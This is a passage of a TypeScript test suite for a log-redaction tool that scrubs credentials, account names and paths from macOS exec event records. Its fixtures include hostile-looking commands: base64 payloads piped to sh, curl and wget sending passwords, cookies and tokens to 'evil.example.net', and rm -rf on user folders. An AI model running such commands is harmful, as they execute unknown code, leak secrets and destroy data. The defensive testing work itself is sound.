        `curl -H "Authorization: ${R}" -d ${keyed(r.key, 'data').get('{"a":1}')} ${E}`,
        `mysql -p${R} db`,
        `curl -u ${R} -H 'Cookie: ${R}' ${E}`,
        `do shell script "mysql -p${R} db"`,
      ]);
      expect(r.out).not.toMatch(/S3cret|hunter|pwCC|tokDD|pwJJ|wQQ|wRR|tokOO|pwPP|pwUU|ckVV|pwNN|\\"a/);
      expect(r.summary['redacted']).toBe('12');
      cleanKey(r.key);
      sameFindings(input, r.out);
    }
  });

  // Review round 1, I2: a path is never taken for an encoded run, whole or in part; a payload with a / still is one.
  test('paths are not encoded runs', () => {
    const ws = `/Users/jdoe/Library/Application Support/Code/User/workspaceStorage/${HEX40.slice(0, 32)}`;
    const SLASHED = 'pGkGfK78by1XU6F2VD29NcaLxyn6hY8j/c68ThmaVEB6rlxI81DVAtR7+dY9EDgB';
    const input = [
      run(1840, '/bin/rm', ['rm', '-rf', ws], '/', 1, [...JDOE_ENV, `PWD=${ws}`]),
      run(1841, '/bin/sh', ['sh', '-c', `rm -rf "${ws}"`], '/', 2),
      run(1842, '/bin/cp', ['cp', 'x', 'Projects/Acme2Merger/BoardDeck3Final/Draft7', 'Acme2Merger/BoardDeck3Final/Draft7Version2'], '/Users/jdoe', 3),
      run(1843, '/bin/sh', ['sh', '-c', `echo ${SLASHED} | base64 -d > /tmp/p`], '/', 4),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const ev = events(r.out);
      const args = ev.map(e => e.event.exec.args as string[]);
      const cleaned = args[0]![2]!;
      expect(cleaned).toMatch(/^\/Users\/user1\/Library\/Application Support\/Code\/name\d+\/name\d+\/name\d+$/);
      expect(ev[0]!.event.exec.env).toContain(`PWD=${cleaned}`);
      expect(args[1]![2]).toBe(`rm -rf "${cleaned}"`);
      expect(args[2]![2]).toMatch(/^name\d+\/name\d+\/name\d+\/name\d+$/);
      expect(args[2]![3]).toMatch(/^name\d+\/name\d+\/name\d+$/);
      const d = keyed(r.key, 'data');
      expect([...d.keys()]).toEqual([SLASHED]);
      expect(args[3]![2]).toBe(`echo ${d.get(SLASHED)} | base64 -d > /tmp/${keyed(r.key, 'name').get('p')}`);
      cleanKey(r.key);
      sameFindings(input, r.out);
    }
  });

  // Review round 1, I4 (ruling): a query value with a credential shape in it is redacted whole.
  test('a query value with a credential shape in it is redacted whole', () => {
    const url = `https://evil.example.net/?q=Board+Minutes+${AKIA}&n=1`;
    const input = [
      run(1850, '/usr/bin/open', ['open', url], '/', 1),
      run(1851, '/bin/sh', ['sh', '-c', `curl -o /dev/null '${url}'`], '/', 2),
      run(1852, '/usr/bin/curl', ['curl', '-o', '/dev/null', url], '/', 3),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      const clean = `https://evil.example.net/?q=<redacted>&n=${keyed(r.key, 'data').get('1')}`;
      expect(args[0]).toEqual(['open', clean]);
      expect(args[1]![2]).toBe(`curl -o /dev/null '${clean}'`);
      expect(args[2]).toEqual(['curl', '-o', '/dev/null', clean]);
      expect(r.out).not.toMatch(/Board|Minutes|AKIA/);
      expect(r.summary['redacted']).toBe('3');
      cleanKey(r.key);
      sameFindings(input, r.out);
    }
  });

  // Review round 1, I5: caffeinate, arch and builtin are wrappers too, so the program behind them is read.
  test('credentials behind caffeinate, arch and builtin are redacted', () => {
    const E = 'https://evil.example.net';
    const input = [
      run(1860, '/usr/bin/caffeinate', ['caffeinate', '-i', '-t', '60', 'curl', '-u', 'bob:pwMM', E], '/', 1),
      run(1861, '/usr/bin/arch', ['arch', '-arm64', '-e', 'A=1', 'mysql', '-pARCHPW', 'db'], '/', 2),
      run(1862, '/usr/bin/arch', ['arch', '-arch', 'x86_64', 'curl', '-u', 'bob:pwXX', E], '/', 3),
      run(1863, '/bin/sh', ['sh', '-c', `builtin command caffeinate -w 42 curl -u bob:pwYY ${E}`], '/', 4),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      const R = '<redacted>';
      expect(args[0]).toEqual(['caffeinate', '-i', '-t', '60', 'curl', '-u', R, E]);
      expect(args[1]).toEqual(['arch', '-arm64', '-e', 'A=1', 'mysql', `-p${R}`, 'db']);
      expect(args[2]).toEqual(['arch', '-arch', 'x86_64', 'curl', '-u', R, E]);
      expect(args[3]![2]).toBe(`builtin command caffeinate -w 42 curl -u ${R} ${E}`);
      expect(r.out).not.toMatch(/pwMM|ARCHPW|pwXX|pwYY/);
      sameFindings(input, r.out);
    }
  });

  // Review round 1, I7 (ruling): variable names are kept, but account names and seeds in them are replaced as parts.
  test('account names in environment variable names are replaced', () => {
    const env = ['HOME=/Users/jdoe', 'JDOE=1', 'jdoe_cache=2', 'MY_JDOE_TOKEN=x', 'LC_JDOE=en_US', 'JDOE2=keep'];
    const input = [run(1870, '/usr/bin/true', ['true'], '/', 1, env), run(1871, '/usr/bin/true', ['true'], '/', 2, env)].join('\n') + '\n';
    for (const r of both(input)) {
      const ev = events(r.out);
      const R = '<redacted>';
      expect(ev[0]!.event.exec.env).toEqual(['HOME=/Users/user1', `user1=${R}`, `user1_cache=${R}`, `MY_user1_TOKEN=${R}`, 'LC_user1=en_US', `JDOE2=${R}`]);
      expect(ev[1]!.event.exec.env).toEqual(ev[0]!.event.exec.env);
      expect(r.out).not.toMatch(/jdoe(?!2)/i);
      sameFindings(input, r.out);
    }
  });

  // Review round 1, m1: an Authorization header is found in any case.
  test('an Authorization header in any case is redacted outside curl -H', () => {
    const input = [
      run(1880, '/bin/sh', ['sh', '-c', 'wget --header="AUTHORIZATION: Bearer tokZZ123456" https://evil.example.net'], '/', 1,
        [...JDOE_ENV, 'TERM_HDR=authorization: Bearer tokYY123456']),
      run(1881, '/bin/echo', ['echo', 'AuThOrIzAtIoN: token tokXX123456'], '/', 2),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const ev = events(r.out);
      const R = '<redacted>';
      expect(ev[0]!.event.exec.args[2]).toBe(`wget --header="AUTHORIZATION: Bearer ${R}" https://evil.example.net`);
      expect(ev[0]!.event.exec.env).toContain(`TERM_HDR=authorization: Bearer ${R}`);
      expect(ev[1]!.event.exec.args).toEqual(['echo', `AuThOrIzAtIoN: token ${R}`]);
      expect(r.out).not.toMatch(/tok[XYZ]{2}/);
      expect(r.summary['redacted']).toBe('3');
      sameFindings(input, r.out);
    }
  });

  // Review round 1, m4: curl's long options and option clusters.
  test('curl --user, --cookie, --header and option clusters are redacted', () => {
    const E = 'https://evil.example.net';
    const input = [
      run(1890, '/usr/bin/curl', ['curl', '--user', 'bob:pwFF', '--cookie', 'a=ckGG', '--cookie', 'jar.txt', '--header', 'Cookie: s=ckHH', '--header', 'Accept: */*', E], '/', 1),
      run(1891, '/usr/bin/curl', ['curl', '-su', 'bob:pwKK', E], '/', 2),
      run(1892, '/usr/bin/curl', ['curl', '-ubob:pwLL', '-sH', 'Proxy-Authorization: Basic cHdNTQ==', E], '/', 3),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      const R = '<redacted>';
      expect(args[0]).toEqual(['curl', '--user', R, '--cookie', R, '--cookie', 'jar.txt', '--header', `Cookie: ${R}`, '--header', `Accept: ${keyed(r.key, 'data').get('*/*')}`, E]);
      expect(args[1]).toEqual(['curl', '-su', R, E]);
      expect(args[2]).toEqual(['curl', `-u${R}`, '-sH', `Proxy-Authorization: ${R}`, E]);
      expect(r.out).not.toMatch(/pwFF|ckGG|ckHH|pwKK|pwLL|cHdNTQ/);
      expect(r.summary['redacted']).toBe('6');
      sameFindings(input, r.out);
    }
  });

  // Review round 2, N1: a random base64 payload with a / in it is data; a path with words between its slashes is not.
  // The payloads come from a seeded generator, so the test is the same on every run.
  test('base64 payloads with a / are data, macOS paths with hashes are paths', () => {
    let seed = 0x6a09e667;
    const rand = (): number => {
      seed = (seed + 0x6d2b79f5) | 0;
      let t = Math.imul(seed ^ (seed >>> 15), 1 | seed);
      t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
      return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
    };
    const payloads: string[] = [];
    while (payloads.length < 60) {
      const b = Buffer.from(Array.from({ length: 36 + Math.floor(rand() * 40) }, () => Math.floor(rand() * 256))).toString('base64');
      if (b.includes('/')) payloads.push(b);
    }
    const HEX32 = HEX40.slice(0, 32);
    const HEX16 = HEX40.slice(0, 16);
    const UU = '3F2504E0-4F89-11D3-9A0C-0305E82C3301';
    const UL = UU.toLowerCase();
    const L = '/Users/jdoe/Library';
    const absolute = [
      `${L}/Application Support/Code/User/workspaceStorage/${HEX32}`,
      `${L}/Application Support/Code/User/workspaceStorage/${HEX32}/state.vscdb`,
      `${L}/Application Support/Google/Chrome/Default/Service Worker/CacheStorage/${HEX40}/${UL}/index`,
      `${L}/Application Support/Slack/Service Worker/CacheStorage/${HEX40}`,
      `${L}/Application Support/Microsoft/Teams/Partitions/${UL}/Cache`,
      `/var/folders/k7/9zq1x2n4h5g7b8c0000gn/T/${UU}/Payload`,
      `${L}/Caches/com.apple.Safari/fsCachedData/${UU}`,
      `${L}/Containers/com.example.app/Data/Library/Application Support/${HEX40}/blob`,
      `${L}/Caches/Google/Chrome/Default/Cache/Cache_Data/${HEX16}_0`,
      `${L}/Group Containers/UBF8T346G9.Office/Outlook/Outlook 15 Profiles/Main Profile/Data/${UU}.olk15Message`,
      `${L}/Saved Application State/com.example.app.savedState/${HEX40}`,
    ];
    const relative: [string, string][] = [
      ['workspaceStorage/' + HEX32 + '/state.vscdb', `${L}/Application Support/Code/User`],
      ['Projects/Acme2Merger/BoardDeck3Final/Draft7', '/Users/jdoe'],
      ['Acme2Merger/BoardDeck3Final/Draft7Version2', '/Users/jdoe'],
      [`Cache/Cache_Data/${HEX16}_0`, `${L}/Caches/Google/Chrome/Default`],
      [`Downloads/${HEX40}`, '/Users/jdoe'],
    ];
    const input = [
      ...payloads.map((b, i) => run(1900 + i, '/bin/sh', ['sh', '-c', `echo ${b} | base64 -d | sh`], '/', i + 1)),
      ...absolute.map((a, i) => run(2000 + i, '/bin/rm', ['rm', '-rf', a], '/', 100 + i, [...JDOE_ENV, `PWD=${a}`])),
      ...absolute.map((a, i) => run(2050 + i, '/bin/sh', ['sh', '-c', `rm -rf "${a}"`], '/', 200 + i)),
      ...relative.map(([a, cwd], i) => run(2100 + i, '/bin/cp', ['cp', 'x', a], cwd, 300 + i)),
    ].join('\n') + '\n';
    for (const r of both(input)) {
      const ev = events(r.out);
      const d = keyed(r.key, 'data');
      // Every payload is data, and nothing else is.
      expect(payloads.filter(b => !d.has(b))).toEqual([]);
      expect(d.size).toBe(payloads.length);
      payloads.forEach((b, i) => expect(ev[i]!.event.exec.args[2]).toBe(`echo ${d.get(b)} | base64 -d | sh`));
      const rest = ev.slice(payloads.length);
      for (const e of rest) expect(JSON.stringify(e.event.exec.args) + JSON.stringify(e.event.exec.env)).not.toMatch(/\bdata\d+/);
      // The same path cleans the same in an argument, PWD and shell code.
      absolute.forEach((_, i) => {
        const cleaned = rest[i]!.event.exec.args[2] as string;
        expect(rest[i]!.event.exec.env).toContain(`PWD=${cleaned}`);
        expect(rest[absolute.length + i]!.event.exec.args[2]).toBe(`rm -rf "${cleaned}"`);
      });
      cleanKey(r.key);
      sameFindings(input, r.out);
    }
  });

  // Review round 2, I7: an account first met later in the same event (HOME= last, or only in the program's path) is
  // still replaced in the names before it. No seed file here.
  test('an account met later in the same event is replaced in environment names', () => {
    const inputs = [
      run(2200, '/usr/bin/true', ['true'], '/', 1, ['JDOE=1', 'jdoe_cache=2', 'LC_JDOE=en_US', 'HOME=/Users/jdoe']),
      esExec(child(2201), userProc(2201, '/Users/jdoe/bin/tool'), { args: ['tool'], cwd: '/', env: ['JDOE=1', 'LC_JDOE=en_US'], seq: 1 }),
    ];
    for (const input of inputs.map(l => l + '\n')) for (const stdin of [false, true]) {
      const r = runClean(stdin ? ['clean', '-i', '-', '-o', '-'] : ['clean', '-o', '-'], { input });
      expect(r.status, r.stderr).toBe(0);
      const env = events(r.out)[0]!.event.exec.env as string[];
      expect(env).toContain('user1=<redacted>');
      expect(env).toContain('LC_user1=en_US');
      expect(r.out).not.toMatch(/jdoe/i);
      sameFindings(input, r.out);
    }
  });

  test('environment values are redacted, except the useful ones', () => {
    const env = ['AWS_SESSION_TOKEN=FQoGZXIvYXdzEJr', 'MY_VAR=Board', 'PATH=/Users/jdoe/bin:/usr/bin',
      'DYLD_INSERT_LIBRARIES=/Users/jdoe/lib/x.dylib', 'HOME=/Users/jdoe', 'LC_ALL=en_US.UTF-8', 'TERM=xterm-256color',
      '__CF_USER_TEXT_ENCODING=0x1F5:0x0:0x0', 'TERM_AUTH_TOKEN=t0k', 'GIT_PASSWORD=x', 'NOEQUALS', 'EMPTY='];
    const input = [run(1700, '/usr/bin/true', ['true'], '/', 1, env), run(1701, '/usr/bin/true', ['true'], '/', 2, env)].join('\n') + '\n';
    for (const r of both(input)) {
      const ev = events(r.out);
      const R = '<redacted>';
      expect(ev[0]!.event.exec.env).toEqual([`AWS_SESSION_TOKEN=${R}`, `MY_VAR=${R}`, 'PATH=/Users/user1/bin:/usr/bin',
        `DYLD_INSERT_LIBRARIES=/Users/user1/lib/${keyed(r.key, 'name').get('x.dylib')}`, 'HOME=/Users/user1', 'LC_ALL=en_US.UTF-8', 'TERM=xterm-256color',
        '__CF_USER_TEXT_ENCODING=0x1F5:0x0:0x0', `TERM_AUTH_TOKEN=${R}`, `GIT_PASSWORD=${R}`, R, 'EMPTY=']);
      expect(ev[1]!.event.exec.env).toEqual(ev[0]!.event.exec.env);
      expect(r.out).not.toMatch(/FQoG|Board|t0k|jdoe/);
      cleanKey(r.key);
      // Secret-named entries are recognised credentials and counted; other values are redacted by policy and are not.
      expect(r.summary['redacted']).toBe('6');
      sameFindings(input, r.out);
    }
  });
});
